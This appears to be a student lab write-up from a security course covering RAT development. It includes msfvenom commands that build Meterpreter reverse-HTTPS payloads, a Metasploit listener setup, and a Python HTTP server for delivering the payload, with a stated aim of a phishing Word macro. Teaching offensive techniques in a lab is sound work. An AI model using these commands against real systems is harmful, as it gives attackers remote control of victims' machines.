# SEC 335 - Week 6 - 10/04/2026

<h1> Phase 0: RAT Development </h1>
<h3> Objective: Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.
</h3>

<h1> Phase 0: Documentation </h1>

<h3> RAT 1</h3>
<img width="1162" height="610" alt="image" src="https://github.com/user-attachments/assets/17c60193-f6e7-41c2-a98a-aca668bd2e21" />

```shell

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.34 LPORT=12001 -f exe -o rat1.exe

```

<h3> RAT 2</h3>
<img width="1294" height="667" alt="image" src="https://github.com/user-attachments/assets/67b6f297-505f-4577-8978-ec236ae7a705" />


```shell

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.34 LPORT=12002 -f exe -o rat2.exe

```

<h3> Setting up listener </h3>

<img width="907" height="380" alt="image" src="https://github.com/user-attachments/assets/50ebd82c-993b-4e3e-9ceb-b4705b0a7b19" />

```shell

msfconsole

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.34
set LPORT 12001
run

```

<h1> Phase 1: RAT Development </h1>
<h3> Objective: Establish a foothold on the Windows 10 target as the user champuser, simulating a social engineering attack vector where a malicious Microsoft Word document triggers an automatic download and execution of the RAT.
</h3>

<h1> Phase 1: Documentation </h1>
<h3> Exfiltrating RAT 1</h3>
<img width="645" height="471" alt="image" src="https://github.com/user-attachments/assets/7858272e-9f5c-470e-9ff8-e3230f00d599" />

```shell
python3 -m http.server 8000
```